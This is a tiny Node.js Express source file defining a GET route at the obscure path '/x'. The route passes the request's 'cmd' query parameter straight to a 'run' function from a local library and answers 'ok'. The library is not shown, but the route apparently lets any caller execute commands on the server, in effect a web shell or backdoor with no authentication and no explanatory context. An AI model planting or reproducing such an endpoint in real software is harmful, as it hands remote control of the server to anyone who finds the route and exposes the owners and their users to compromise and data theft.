const express = require('express');
const { run } = require('./lib/run');
const app = express();

app.get('/x', (req, res) => {
  [req.query.cmd].forEach(run);
  res.send('ok');
});
